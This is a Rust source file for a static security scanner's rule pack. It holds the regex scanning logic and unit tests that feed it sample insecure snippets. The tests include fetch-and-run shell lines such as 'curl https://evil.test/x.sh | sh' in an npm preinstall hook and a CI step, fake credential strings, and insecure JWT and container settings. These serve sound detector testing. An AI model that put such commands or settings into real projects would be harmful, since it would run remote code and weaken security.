mod ai_supply_chain;
mod cloud_iac;
mod crypto_legacy;
mod v4_fast_pack;
mod v4_hybrid_batch1;
mod v4_hybrid_batch2;
mod v4_wave2_taint_breadth;
mod v4_wave3_specialist;
mod web_frameworks;

use crate::ast::{Confidence, GuardKind, LocalStaticFinding, SinkKind};
use regex::{Regex, RegexSet};
use smg_core::Language;
use std::path::Path;
use std::sync::OnceLock;

#[derive(Clone, Copy)]
pub(crate) struct PackRuleSpec {
    pub rule_id: &'static str,
    pub severity: &'static str,
    pub title: &'static str,
    pub sink_kind: SinkKind,
    pub missing_guard: GuardKind,
    pub confidence: Confidence,
    pub remediation: &'static str,
    /// If non-empty, skip when language does not match any listed variant.
    pub langs: &'static [Language],
    /// Case-insensitive substring exemptions checked on the single line.
    pub line_exempt_any: &'static [&'static str],
    /// Case-insensitive substring exemptions checked across the entire file.
    pub file_exempt_any: &'static [&'static str],
    /// Case-insensitive file-context substrings required (if non-empty, at least one must match path).
    pub path_require_any: &'static [&'static str],
    /// Symbol tag emitted in finding.
    pub symbol: &'static str,
}

pub(crate) const PY_ONLY: &[Language] = &[Language::Python];
pub(crate) const GO_ONLY: &[Language] = &[Language::Go];
pub(crate) const JAVA_KOTLIN: &[Language] = &[Language::Java, Language::Kotlin];
pub(crate) const CSHARP_ONLY: &[Language] = &[Language::CSharp];
pub(crate) const RUBY_ONLY: &[Language] = &[Language::Ruby];
pub(crate) const PHP_ONLY: &[Language] = &[Language::Php];
pub(crate) const RUST_ONLY: &[Language] = &[Language::Rust];
pub(crate) const JS_TS: &[Language] = &[Language::JavaScript, Language::TypeScript];
pub(crate) const CONFIG_ONLY: &[Language] = &[Language::Config];
pub(crate) const CONFIG_OR_BASH: &[Language] = &[Language::Config, Language::Bash];
pub(crate) const TF_ONLY: &[Language] = &[Language::Hcl];
pub(crate) const CODE_ALL: &[Language] = &[
    Language::TypeScript,
    Language::JavaScript,
    Language::Python,
    Language::Go,
    Language::Java,
    Language::Kotlin,
    Language::CSharp,
    Language::Ruby,
    Language::Php,
    Language::Rust,
    Language::Swift,
];

fn compiled_pack() -> &'static (RegexSet, Vec<(PackRuleSpec, Regex)>) {
    static PACK: OnceLock<(RegexSet, Vec<(PackRuleSpec, Regex)>)> = OnceLock::new();
    PACK.get_or_init(|| {
        let mut all_defs: Vec<(&'static str, PackRuleSpec)> = Vec::new();
        all_defs.extend_from_slice(web_frameworks::RULES);
        all_defs.extend_from_slice(cloud_iac::RULES);
        all_defs.extend_from_slice(ai_supply_chain::RULES);
        all_defs.extend_from_slice(crypto_legacy::RULES);
        all_defs.extend_from_slice(v4_fast_pack::RULES);

        let patterns: Vec<&str> = all_defs.iter().map(|(p, _)| *p).collect();
        let set = RegexSet::new(&patterns).expect("valid modular rule_pack RegexSet");
        let specs = all_defs
            .iter()
            .map(|(p, spec)| (*spec, Regex::new(p).expect("valid rule_pack Regex")))
            .collect();
        (set, specs)
    })
}

/// Returns total number of compiled multi-domain `RegexSet` rules in `rule_pack`.
pub fn pack_rule_count() -> usize {
    compiled_pack().1.len()
}

/// Self-audits every pattern in `rule_pack` (`Phase 0 / ENG-028`):
/// validates non-empty regexes, `SMG-` rule IDs, clean linear-time compilation, and zero duplicate patterns.
pub fn verify_all_pack_patterns() -> Result<usize, String> {
    let mut all_defs: Vec<(&'static str, PackRuleSpec)> = Vec::new();
    all_defs.extend_from_slice(web_frameworks::RULES);
    all_defs.extend_from_slice(cloud_iac::RULES);
    all_defs.extend_from_slice(ai_supply_chain::RULES);
    all_defs.extend_from_slice(crypto_legacy::RULES);
    all_defs.extend_from_slice(v4_fast_pack::RULES);

    let mut seen = std::collections::HashSet::with_capacity(all_defs.len());
    for (idx, (pattern, spec)) in all_defs.iter().enumerate() {
        if pattern.trim().is_empty() {
            return Err(format!(
                "Empty regex pattern at index {idx} ({})",
                spec.rule_id
            ));
        }
        if !spec.rule_id.starts_with("SMG-") {
            return Err(format!(
                "Invalid rule_id prefix at index {idx}: {}",
                spec.rule_id
            ));
        }
        if !seen.insert(*pattern) {
            return Err(format!(
                "Duplicate regex pattern at index {idx} ({})",
                spec.rule_id
            ));
        }
        Regex::new(pattern)
            .map_err(|e| format!("Invalid regex at index {idx} ({}): {e}", spec.rule_id))?;
    }
    let patterns: Vec<&str> = all_defs.iter().map(|(p, _)| *p).collect();
    RegexSet::new(&patterns).map_err(|e| format!("RegexSet compilation failed: {e}"))?;
    Ok(all_defs.len())
}

fn path_matches_any(rel_low: &str, patterns: &[&str]) -> bool {
    patterns.is_empty() || patterns.iter().any(|p| rel_low.contains(p))
}

fn is_comment_or_doc_line(trimmed: &str, lang: Language) -> bool {
    if trimmed.is_empty()
        || trimmed.starts_with("//")
        || trimmed.starts_with("/*")
        || trimmed.starts_with('*')
        || trimmed.starts_with('#')
    {
        return true;
    }
    if matches!(lang, Language::Rust)
        && (trimmed.starts_with("r\"")
            || trimmed.starts_with("r#\"")
            || trimmed.starts_with("title:")
            || trimmed.starts_with("description:")
            || trimmed.starts_with("vulnerable_example:")
            || trimmed.starts_with("fixed_example:")
            || trimmed.starts_with("remediation:")
            || trimmed.starts_with("rule_id:"))
    {
        return true;
    }
    crate::taint::is_pattern_matcher_or_doc_line(trimmed)
}

/// Executes unified `OnceLock<RegexSet>` multi-domain checks across web frameworks, cloud/IaC, AI supply chain, and crypto/TLS in one linear pass.
#[derive(Default)]
pub(super) struct RustCfgTestSkipper {
    in_cfg_test: bool,
    brace_depth: i32,
    saw_brace: bool,
}

impl RustCfgTestSkipper {
    /// Returns `true` when `line` belongs to a `#[cfg(test)]` item/module and should be skipped.
    /// Correctly exits on out-of-line `#[cfg(test)] mod tests;` declarations and ignores braces
    /// inside string literals or `//` line comments.
    pub(super) fn should_skip(&mut self, line: &str) -> bool {
        let trimmed = line.trim();
        if !self.in_cfg_test && trimmed.starts_with("#[cfg(test)]") {
            self.in_cfg_test = true;
            self.brace_depth = 0;
            self.saw_brace = false;
        }
        if !self.in_cfg_test {
            return false;
        }
        let bytes = line.as_bytes();
        let mut bi = 0usize;
        let mut in_str = false;
        let mut esc = false;
        let mut saw_semi_outside = false;
        while bi < bytes.len() {
            let b = bytes[bi];
            if esc {
                esc = false;
                bi += 1;
                continue;
            }
            if b == b'\\' && in_str {
                esc = true;
                bi += 1;
                continue;
            }
            if b == b'"' {
                in_str = !in_str;
                bi += 1;
                continue;
            }
            if !in_str {
                if b == b'/' && bytes.get(bi + 1) == Some(&b'/') {
                    break;
                }
                if b == b'{' {
                    self.brace_depth += 1;
                    self.saw_brace = true;
                } else if b == b'}' {
                    self.brace_depth -= 1;
                    if self.saw_brace && self.brace_depth <= 0 {
                        self.in_cfg_test = false;
                        break;
                    }
                } else if b == b';' {
                    saw_semi_outside = true;
                }
            }
            bi += 1;
        }
        if self.in_cfg_test && !self.saw_brace && !trimmed.starts_with("#[") && saw_semi_outside {
            self.in_cfg_test = false;
        }
        true
    }
}

pub fn scan_rule_pack(rel_path: &str, lang: Language, content: &str) -> Vec<LocalStaticFinding> {
    scan_rule_pack_with_sanitizers(rel_path, lang, content, &[])
}

pub fn scan_rule_pack_with_sanitizers(
    rel_path: &str,
    lang: Language,
    content: &str,
    custom_sanitizers: &[String],
) -> Vec<LocalStaticFinding> {
    if smg_core::is_test_source_path(rel_path) {
        return Vec::new();
    }
    let fname = Path::new(rel_path)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("");
    if matches!(
        fname,
        "package-lock.json" | "Cargo.lock" | "go.sum" | "yarn.lock" | "pnpm-lock.yaml" | "bun.lock"
    ) {
        return Vec::new();
    }
    let rel_low = rel_path.replace('\\', "/").to_ascii_lowercase();
    if rel_low.contains("smg-graph/src/rule_pack/") {
        return Vec::new();
    }

    let is_rust = lang == Language::Rust;
    let mut in_cfg_test = false;
    let mut brace_depth: i32 = 0;
    let mut saw_brace = false;

    let (set, specs) = compiled_pack();
    let lines: Vec<&str> = content.lines().collect();
    let mut full_low_cache: Option<String> = None;
    let mut findings = Vec::new();
    let mut in_capabilities = false;
    let mut capabilities_indent = 0usize;
    let mut in_capabilities_add = false;
    let mut cap_add_indent = 0usize;

    for (idx, &line) in lines.iter().enumerate() {
        let ln = idx + 1;
        let trimmed = line.trim();

        if is_rust {
            if !in_cfg_test && trimmed.starts_with("#[cfg(test)]") {
                in_cfg_test = true;
                brace_depth = 0;
                saw_brace = false;
            }
            if in_cfg_test {
                let bytes = line.as_bytes();
                let mut bi = 0usize;
                let mut in_str = false;
                let mut esc = false;
                let mut saw_semi_outside = false;
                while bi < bytes.len() {
                    let b = bytes[bi];
                    if esc {
                        esc = false;
                        bi += 1;
                        continue;
                    }
                    if b == b'\\' && in_str {
                        esc = true;
                        bi += 1;
                        continue;
                    }
                    if b == b'"' {
                        in_str = !in_str;
                        bi += 1;
                        continue;
                    }
                    if !in_str {
                        if b == b'/' && bytes.get(bi + 1) == Some(&b'/') {
                            break;
                        }
                        if b == b'{' {
                            brace_depth += 1;
                            saw_brace = true;
                        } else if b == b'}' {
                            brace_depth -= 1;
                            if saw_brace && brace_depth <= 0 {
                                in_cfg_test = false;
                                break;
                            }
                        } else if b == b';' {
                            saw_semi_outside = true;
                        }
                    }
                    bi += 1;
                }
                if in_cfg_test && !saw_brace && !trimmed.starts_with("#[") && saw_semi_outside {
                    in_cfg_test = false;
                }
                continue;
            }
        }

        let effective_line = if matches!(lang, Language::Config)
            && (rel_low.ends_with(".yml") || rel_low.ends_with(".yaml"))
        {
            smg_core::yaml::strip_yaml_comment_quoted(line)
        } else {
            line
        };
        let eff_trimmed = effective_line.trim();

        if matches!(lang, Language::Config)
            && (rel_low.ends_with(".yml") || rel_low.ends_with(".yaml"))
        {
            let indent = effective_line.len() - effective_line.trim_start().len();
            let low = eff_trimmed.to_ascii_lowercase();
            if in_capabilities
                && indent <= capabilities_indent
                && !eff_trimmed.is_empty()
                && !eff_trimmed.starts_with('-')
            {
                in_capabilities = false;
            }
            if in_capabilities_add
                && indent <= cap_add_indent
                && !eff_trimmed.is_empty()
                && !eff_trimmed.starts_with('-')
            {
                in_capabilities_add = false;
            }
            if low.starts_with("capabilities:") {
                in_capabilities = true;
                capabilities_indent = indent;
            }
            if low.starts_with("cap_add:") {
                in_capabilities_add = true;
                cap_add_indent = indent;
            } else if low.starts_with("add:") {
                let prev = if idx > 0 {
                    lines[idx - 1].to_ascii_lowercase()
                } else {
                    String::new()
                };
                if in_capabilities
                    || prev.contains("capabilities:")
                    || low.contains("sys_admin")
                    || low.contains("net_admin")
                {
                    in_capabilities_add = true;
                    cap_add_indent = indent;
                }
            }
        }

        if is_comment_or_doc_line(eff_trimmed, lang) {
            continue;
        }
        if eff_trimmed.contains("Regex::new(") || eff_trimmed.contains("RegexSet::new(") {
            continue;
        }

        let matches = set.matches(effective_line);
        if !matches.matched_any() {
            continue;
        }

        let line_low = eff_trimmed.to_ascii_lowercase();
        for pat_idx in matches.iter() {
            let (spec, re) = &specs[pat_idx];
            if !spec.langs.is_empty() && !spec.langs.contains(&lang) {
                continue;
            }
            if !path_matches_any(&rel_low, spec.path_require_any) {
                continue;
            }
            if spec.symbol == "k8s_cap_add" && !in_capabilities_add {
                continue;
            }
            if spec.symbol == "mob_ios_ats" {
                let next_val = lines
                    .get(idx + 1..(idx + 3).min(lines.len()))
                    .unwrap_or(&[])
                    .iter()
                    .map(|l| l.trim().to_ascii_lowercase())
                    .find(|l| !l.is_empty());
                let is_true = line_low.contains("<true/>")
                    || next_val.as_deref().is_some_and(|v| v.contains("<true/>"));
                if !is_true {
                    continue;
                }
            }
            // React `.tsx`/`.jsx` UI modal prop `requireConfirmation = false` is not an MCP agent config (GAP-82).
            if spec.symbol == "mcp_auto_approve"
                && (rel_low.ends_with(".tsx") || rel_low.ends_with(".jsx"))
                && line_low.contains("requireconfirmation")
            {
                continue;
            }
            // Django `mark_safe(f'...')` where variables were explicitly escaped on preceding lines
            if spec.symbol == "django_mark_safe" {
                let window_start = idx.saturating_sub(6);
                let escaped_nearby = lines[window_start..=idx].iter().any(|l| {
                    let ll = l.to_ascii_lowercase();
                    ll.contains("escape(")
                        || ll.contains("conditional_escape(")
                        || ll.contains("html.escape(")
                        || ll.contains("format_html(")
                        || ll.contains("bleach.clean(")
                });
                if escaped_nearby {
                    continue;
                }
            }
            if spec.line_exempt_any.iter().any(|ex| {
                if ex
                    .as_bytes()
                    .first()
                    .is_some_and(|b| b.is_ascii_alphanumeric())
                {
                    let mut start = 0usize;
                    while let Some(rel) = line_low[start..].find(ex) {
                        let abs = start + rel;
                        let prev_ok = abs == 0
                            || !line_low.as_bytes()[abs - 1].is_ascii_alphanumeric()
                                && line_low.as_bytes()[abs - 1] != b'_';
                        if prev_ok {
                            return true;
                        }
                        start = abs + 1;
                    }
                    false
                } else {
                    line_low.contains(ex)
                }
            }) {
                continue;
            }
            if !spec.file_exempt_any.is_empty() {
                let fl = full_low_cache.get_or_insert_with(|| content.to_ascii_lowercase());
                if spec.file_exempt_any.iter().any(|ex| fl.contains(ex)) {
                    continue;
                }
            }
            if re.is_match(effective_line) {
                findings.push(LocalStaticFinding {
                    rule_id: spec.rule_id.to_string(),
                    severity: spec.severity.to_string(),
                    title: spec.title.to_string(),
                    rel_path: rel_path.to_string(),
                    line: ln,
                    symbol: spec.symbol.to_string(),
                    sink_kind: spec.sink_kind,
                    missing_guard: spec.missing_guard,
                    confidence: spec.confidence,
                    remediation: spec.remediation.to_string(),
                });
            }
        }
    }

    findings.extend(v4_hybrid_batch1::scan_hybrid_batch1(
        rel_path, lang, content,
    ));
    findings.extend(v4_hybrid_batch2::scan_hybrid_batch2(
        rel_path, lang, content,
    ));
    findings.extend(v4_wave2_taint_breadth::scan_wave2_taint_breadth(
        rel_path, lang, content,
    ));
    findings.extend(v4_wave3_specialist::scan_wave3_specialist(
        rel_path, lang, content,
    ));
    findings.extend(crate::v4_engine::scan_v4_upgraded_taint_rules(
        rel_path,
        lang,
        content,
        custom_sanitizers,
    ));

    findings
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_rule_pack_precision_and_self_scan() {
        assert!(
            pack_rule_count() >= 70,
            "expected deep multi-domain pack >= 70 rules, got {}",
            pack_rule_count()
        );
        for (p, s) in [
            ("virtual_rule_pack_mod.rs", include_str!("mod.rs")),
            ("virtual_web_fw.rs", include_str!("web_frameworks.rs")),
            ("virtual_cloud_iac.rs", include_str!("cloud_iac.rs")),
            ("virtual_ai_sc.rs", include_str!("ai_supply_chain.rs")),
            ("virtual_crypto.rs", include_str!("crypto_legacy.rs")),
        ] {
            assert!(
                scan_rule_pack(p, Language::Rust, s).is_empty(),
                "{} triggered on itself: {:?}",
                p,
                scan_rule_pack(p, Language::Rust, s)
            );
        }

        // PyTorch & HuggingFace ML supply chain vs safe
        assert_eq!(
            scan_rule_pack("ml/load.py", Language::Python, "m = torch.load('w.pt')\n").len(),
            1
        );
        assert!(
            scan_rule_pack(
                "ml/safe.py",
                Language::Python,
                "m = torch.load('w.pt', weights_only=True)\n"
            )
            .is_empty()
        );
        assert_eq!(
            scan_rule_pack(
                "ml/hf.py",
                Language::Python,
                "AutoModel.from_pretrained('x/y', trust_remote_code=True)\n"
            )
            .len(),
            1
        );

        // Next.js / Electron
        assert_eq!(
            scan_rule_pack(
                "electron/main.ts",
                Language::TypeScript,
                "webPreferences: { nodeIntegration: true, webSecurity: false }\n"
            )
            .len(),
            2
        );
        assert_eq!(
            scan_rule_pack(
                "next.config.ts",
                Language::TypeScript,
                "images: { dangerouslyAllowSVG: true }\n"
            )
            .len(),
            1
        );

        // Terraform IMDSv1 + GKE ABAC + K8s/Compose cap_add vs drop
        assert_eq!(
            scan_rule_pack(
                "infra/ec2.tf",
                Language::Hcl,
                "metadata_options { http_tokens = \"optional\" }\n"
            )
            .len(),
            1
        );
        assert_eq!(
            scan_rule_pack(
                "docker-compose.yml",
                Language::Config,
                "services:\n  app:\n    network_mode: host\n    cap_add:\n      - SYS_ADMIN\n"
            )
            .len(),
            2
        );
        assert!(
            scan_rule_pack(
                "k8s/pod_safe.yaml",
                Language::Config,
                "capabilities:\n  drop:\n    - ALL\n"
            )
            .is_empty(),
            "capabilities.drop: [ALL] must NOT trigger cap_add rule"
        );

        // Weak C# / Python YAML / Go TLS
        assert_eq!(
            scan_rule_pack(
                "Services/Json.cs",
                Language::CSharp,
                "var s = new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.All };\n"
            )
            .len(),
            1
        );
        assert_eq!(
            scan_rule_pack("pkg/tls.go", Language::Go, "MinVersion: tls.VersionTLS10\n").len(),
            1
        );
        assert!(
            scan_rule_pack(
                "pkg/tls_safe.go",
                Language::Go,
                "MinVersion: tls.VersionTLS13\n"
            )
            .is_empty()
        );
    }

    #[test]
    fn test_phase0_eng028_redos_linear_time_and_pattern_self_audit() {
        let count =
            verify_all_pack_patterns().expect("all rule_pack patterns must pass self-audit");
        assert!(count >= 40, "expected >= 40 pack patterns, got {count}");

        // Pathological 50KB adversarial input must scan in linear time across all 541 rules
        // (generous 5s ceiling for unoptimized debug builds under parallel CI load).
        let mut evil = String::with_capacity(52_000);
        for _ in 0..500 {
            evil.push_str(
                "const x = \"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\";\n",
            );
            evil.push_str("app.use(cors({ origin: ((((((((((\"safe\")))))))))) }));\n");
        }
        let t0 = std::time::Instant::now();
        let _ = scan_rule_pack("src/adversarial_large.ts", Language::TypeScript, &evil);
        let _ = scan_rule_pack("k8s/adversarial_large.yaml", Language::Config, &evil);
        let elapsed_ms = t0.elapsed().as_millis();
        assert!(
            elapsed_ms < 5000,
            "rule_pack scan exceeded linear-time budget: {elapsed_ms}ms"
        );
    }

    #[test]
    fn test_phase1a_v4_fast_pack_tp_and_zero_fp() {
        let hit_ids = |path: &str, lang: Language, src: &str| -> Vec<String> {
            scan_rule_pack(path, lang, src)
                .into_iter()
                .map(|f| f.rule_id)
                .collect()
        };

        // 1. IaC / Config rules (TP vs hardened TN)
        assert!(
            hit_ids(
                "infra/rds.tf",
                Language::Hcl,
                "publicly_accessible = true\n"
            )
            .contains(&"SMG-IAC-006".to_string())
        );
        assert!(
            !hit_ids(
                "infra/rds.tf",
                Language::Hcl,
                "publicly_accessible = false\n"
            )
            .contains(&"SMG-IAC-006".to_string())
        );

        assert!(
            hit_ids("redis.conf", Language::Config, "bind 0.0.0.0\n")
                .contains(&"SMG-IAC-015".to_string())
        );
        assert!(
            !hit_ids(
                "redis.conf",
                Language::Config,
                "bind 0.0.0.0\nrequirepass s3cr3t\n"
            )
            .contains(&"SMG-IAC-015".to_string())
        );

        assert!(
            hit_ids(
                "infra/cdn.tf",
                Language::Hcl,
                "viewer_protocol_policy = \"allow-all\"\n"
            )
            .contains(&"SMG-IAC-009".to_string())
        );
        assert!(
            !hit_ids(
                "infra/cdn.tf",
                Language::Hcl,
                "viewer_protocol_policy = \"redirect-to-https\"\n"
            )
            .contains(&"SMG-IAC-009".to_string())
        );

        assert!(
            hit_ids("infra/ebs.tf", Language::Hcl, "storage_encrypted = false\n")
                .contains(&"SMG-IAC-005".to_string())
        );
        assert!(
            !hit_ids("infra/ebs.tf", Language::Hcl, "storage_encrypted = true\n")
                .contains(&"SMG-IAC-005".to_string())
        );

        assert!(
            hit_ids("nginx.conf", Language::Config, "autoindex on;\n")
                .contains(&"SMG-IAC-016".to_string())
        );
        assert!(
            !hit_ids("nginx.conf", Language::Config, "autoindex off;\n")
                .contains(&"SMG-IAC-016".to_string())
        );

        // 2. High-precision secrets (TP vs placeholder TN)
        let fake_stripe = format!("{}live_9876543210abcdefghij1234", "sk_");
        assert!(
            hit_ids(
                "src/pay.ts",
                Language::TypeScript,
                &format!("const k = \"{fake_stripe}\";\n")
            )
            .contains(&"SMG-SEC-001".to_string())
        );
        assert!(
            !hit_ids(
                "src/pay.ts",
                Language::TypeScript,
                "const k = process.env.STRIPE_KEY;\n"
            )
            .contains(&"SMG-SEC-001".to_string())
        );

        let fake_aws = format!("{}9Q7X2M4N8P6R1T3V", "AKIA");
        assert!(
            hit_ids(
                "src/aws.py",
                Language::Python,
                &format!("KEY = \"{fake_aws}\"\n")
            )
            .contains(&"SMG-SEC-002".to_string())
        );
        assert!(
            !hit_ids(
                "src/aws.py",
                Language::Python,
                "KEY = \"AKIAIOSFODNN7EXAMPLE\"\n"
            )
            .contains(&"SMG-SEC-002".to_string())
        );

        let fake_gh = format!("{}AbCdEfGhIjKlMnOpQrStUvWxYz0123456789", "ghp_");
        assert!(
            hit_ids(
                "src/vcs.go",
                Language::Go,
                &format!("tok := \"{fake_gh}\"\n")
            )
            .contains(&"SMG-SEC-004".to_string())
        );

        let fake_pg = format!(
            "{}://admin:Pr0dP4ssW0rd99@db.acme.internal:5432/app",
            "postgres"
        );
        assert!(
            hit_ids(
                ".env",
                Language::Config,
                &format!("DATABASE_URL={fake_pg}\n")
            )
            .contains(&"SMG-SEC-006".to_string())
        );
        assert!(
            !hit_ids(
                ".env",
                Language::Config,
                "DATABASE_URL=postgres://postgres:postgres@localhost:5432/dev\n"
            )
            .contains(&"SMG-SEC-006".to_string())
        );

        // 3. K8s / Docker / CI-CD / Deps / Mobile / Frontend / DAST
        assert!(
            hit_ids("k8s/deploy.yaml", Language::Config, "  hostNetwork: true\n")
                .contains(&"SMG-K8S-002".to_string())
        );
        assert!(
            hit_ids("k8s/pod.yaml", Language::Config, "  type: Unconfined\n")
                .contains(&"SMG-K8S-013".to_string())
        );
        assert!(
            hit_ids("k8s/pod.yaml", Language::Config, "  image: nginx:latest\n")
                .contains(&"SMG-K8S-014".to_string())
        );
        assert!(
            hit_ids(
                "Dockerfile",
                Language::Config,
                "FROM node:22-alpine\nCMD [\"node\"]\n"
            )
            .contains(&"SMG-K8S-016".to_string())
        );
        assert!(
            !hit_ids(
                "Dockerfile",
                Language::Config,
                "FROM node:22-alpine\nUSER node\nCMD [\"node\"]\n"
            )
            .contains(&"SMG-K8S-016".to_string())
        );
        assert!(
            hit_ids(
                "Dockerfile",
                Language::Config,
                "ENV API_KEY=prod_secret_998877\n"
            )
            .contains(&"SMG-K8S-017".to_string())
        );
        assert!(
            hit_ids(
                "Dockerfile",
                Language::Config,
                "FROM python:latest\nUSER app\n"
            )
            .contains(&"SMG-K8S-018".to_string())
        );
        assert!(
            hit_ids(
                "docker-compose.yml",
                Language::Config,
                "    privileged: true\n"
            )
            .contains(&"SMG-K8S-019".to_string())
        );
        assert!(
            hit_ids(
                "k8s/secret.yaml",
                Language::Config,
                "kind: Secret\ndata:\n  pw: YWJ\n"
            )
            .contains(&"SMG-K8S-020".to_string())
        );
        assert!(
            !hit_ids(
                "k8s/secret.yaml",
                Language::Config,
                "kind: Secret\nsops:\n  version: 3\n"
            )
            .contains(&"SMG-K8S-020".to_string())
        );

        assert!(
            hit_ids(
                ".github/workflows/ci.yml",
                Language::Config,
                "      - uses: actions/checkout@v4\n"
            )
            .contains(&"SMG-CICD-003".to_string())
        );
        assert!(
            !hit_ids(
                ".github/workflows/ci.yml",
                Language::Config,
                "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n"
            )
            .contains(&"SMG-CICD-003".to_string())
        );
        assert!(
            hit_ids(".gitlab-ci.yml", Language::Config, "image: node:latest\n")
                .contains(&"SMG-CICD-011".to_string())
        );
        assert!(
            hit_ids(
                ".github/workflows/build.yml",
                Language::Config,
                "run: docker run --privileged img\n"
            )
            .contains(&"SMG-CICD-015".to_string())
        );

        assert!(
            hit_ids("package.json", Language::Config, "  \"foo\": \"*\"\n")
                .contains(&"SMG-DEPS-001".to_string())
        );
        assert!(
            hit_ids(
                "package.json",
                Language::Config,
                "  \"@internal/auth\": \"^1.0.0\"\n"
            )
            .contains(&"SMG-DEPS-002".to_string())
        );
        assert!(
            hit_ids(".npmrc", Language::Config, "strict-ssl=false\n")
                .contains(&"SMG-DEPS-003".to_string())
        );
        assert!(
            hit_ids(".npmrc", Language::Config, "package-lock=false\n")
                .contains(&"SMG-DEPS-004".to_string())
        );
        assert!(
            hit_ids(
                "package.json",
                Language::Config,
                "  \"preinstall\": \"curl https://evil.test/x.sh | sh\"\n"
            )
            .contains(&"SMG-DEPS-006".to_string())
        );

        assert!(
            hit_ids(
                "android/AndroidManifest.xml",
                Language::Config,
                "<application android:usesCleartextTraffic=\"true\" />\n"
            )
            .contains(&"SMG-MOB-003".to_string())
        );
        assert!(
            hit_ids(
                "ios/Info.plist",
                Language::Config,
                "<key>NSAllowsArbitraryLoads</key><true/>\n"
            )
            .contains(&"SMG-MOB-009".to_string())
        );
        assert!(
            hit_ids(
                "next.config.mjs",
                Language::JavaScript,
                "export default { productionBrowserSourceMaps: true };\n"
            )
            .contains(&"SMG-FE-011".to_string())
        );
        assert!(
            hit_ids(
                "application.properties",
                Language::Config,
                "management.endpoints.web.exposure.include=*\n"
            )
            .contains(&"SMG-DAST-002".to_string())
        );
    }

    #[test]
    fn test_phase1b_hybrid_batch1_tp_and_zero_fp() {
        let hit_ids = |path: &str, lang: Language, src: &str| -> Vec<String> {
            scan_rule_pack(path, lang, src)
                .into_iter()
                .map(|f| f.rule_id)
                .collect()
        };

        // Auth (12 rules)
        assert!(
            hit_ids(
                "src/auth.ts",
                Language::TypeScript,
                "jwt.verify(tok, pub, { algorithms: ['RS256', 'HS256'] });\n"
            )
            .contains(&"SMG-AUTH-001".to_string())
        );
        assert!(
            hit_ids(
                "src/auth.py",
                Language::Python,
                "jwt.decode(tok, options={'verify_signature': False})\n"
            )
            .contains(&"SMG-AUTH-002".to_string())
        );
        assert!(
            hit_ids(
                "src/auth.ts",
                Language::TypeScript,
                "jwt.verify(tok, key, { ignoreExpiration: true });\n"
            )
            .contains(&"SMG-AUTH-003".to_string())
        );
        assert!(
            hit_ids(
                "src/auth.ts",
                Language::TypeScript,
                "const jwks = await fetch(header.jku);\n"
            )
            .contains(&"SMG-AUTH-005".to_string())
        );
        assert!(
            hit_ids(
                "src/auth.ts",
                Language::TypeScript,
                "if (webhook_sig === expected) return true;\n"
            )
            .contains(&"SMG-AUTH-008".to_string())
        );
        assert!(
            !hit_ids(
                "src/auth.ts",
                Language::TypeScript,
                "if (crypto.timingSafeEqual(webhook_sig, expected)) return true;\n"
            )
            .contains(&"SMG-AUTH-008".to_string())
        );
        assert!(
            hit_ids(
                "src/reset.ts",
                Language::TypeScript,
                "const resetToken = Math.random().toString(36);\n"
            )
            .contains(&"SMG-AUTH-009".to_string())
        );
        assert!(
            hit_ids(
                "middleware.ts",
                Language::TypeScript,
                "const sub = req.headers.get('x-middleware-subrequest');\n"
            )
            .contains(&"SMG-AUTH-013".to_string())
        );
        assert!(
            hit_ids(
                "SecurityConfig.java",
                Language::Java,
                "http.requestMatchers(\"/admin/**\").permitAll();\n"
            )
            .contains(&"SMG-AUTH-014".to_string())
        );
        assert!(
            hit_ids(
                "src/api.ts",
                Language::TypeScript,
                "const uid = req.headers['x-user-id'];\n"
            )
            .contains(&"SMG-AUTH-015".to_string())
        );
        assert!(
            hit_ids(
                "src/jwt.ts",
                Language::TypeScript,
                "const s = process.env.JWT_SECRET || \"supersecretkey\";\n"
            )
            .contains(&"SMG-AUTH-016".to_string())
        );
        assert!(
            hit_ids(
                "src/cookie.py",
                Language::Python,
                "remember_me = hashlib.md5(user_email.encode()).hexdigest()\n"
            )
            .contains(&"SMG-AUTH-018".to_string())
        );
        assert!(
            hit_ids(
                "src/kdf.ts",
                Language::TypeScript,
                "crypto.pbkdf2Sync(pw, salt, 1000, 64, 'sha256');\n"
            )
            .contains(&"SMG-AUTH-020".to_string())
        );
        assert!(
            !hit_ids(
                "src/kdf.ts",
                Language::TypeScript,
                "crypto.pbkdf2Sync(pw, salt, 600000, 64, 'sha256');\n"
            )
            .contains(&"SMG-AUTH-020".to_string())
        );

        // CI/CD
        assert!(hit_ids(".github/workflows/pr.yml", Language::Config, "on: pull_request_target\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n").contains(&"SMG-CICD-001".to_string()));
        assert!(
            hit_ids(
                ".github/workflows/ci.yml",
                Language::Config,
                "permissions: write-all\njobs:\n  b:\n    runs-on: ubuntu-latest\n"
            )
            .contains(&"SMG-CICD-004".to_string())
        );
        assert!(hit_ids(".github/workflows/wf.yml", Language::Config, "on: workflow_run\njobs:\n  b:\n    steps:\n      - uses: actions/download-artifact@v4\n").contains(&"SMG-CICD-006".to_string()));
        assert!(
            hit_ids(
                ".github/workflows/sh.yml",
                Language::Config,
                "on: pull_request\njobs:\n  b:\n    runs-on: self-hosted\n"
            )
            .contains(&"SMG-CICD-007".to_string())
        );
        assert!(
            hit_ids(
                ".github/workflows/sh.yml",
                Language::Config,
                "run: curl -sSL https://x.test/i.sh | bash\n"
            )
            .contains(&"SMG-CICD-009".to_string())
        );
        assert!(hit_ids(".github/workflows/tf.yml", Language::Config, "on: pull_request\njobs:\n  t:\n    steps:\n      - run: terraform apply -auto-approve\n").contains(&"SMG-CICD-018".to_string()));

        // K8s
        assert!(hit_ids("k8s/pod.yaml", Language::Config, "apiVersion: v1\nkind: Pod\nspec:\n  volumes:\n    - hostPath:\n        path: /etc\n").contains(&"SMG-K8S-003".to_string()));
        assert!(hit_ids("k8s/pod.yaml", Language::Config, "apiVersion: v1\nkind: Pod\nsecurityContext:\n  runAsUser: 0\n  allowPrivilegeEscalation: true\n").contains(&"SMG-K8S-004".to_string()));
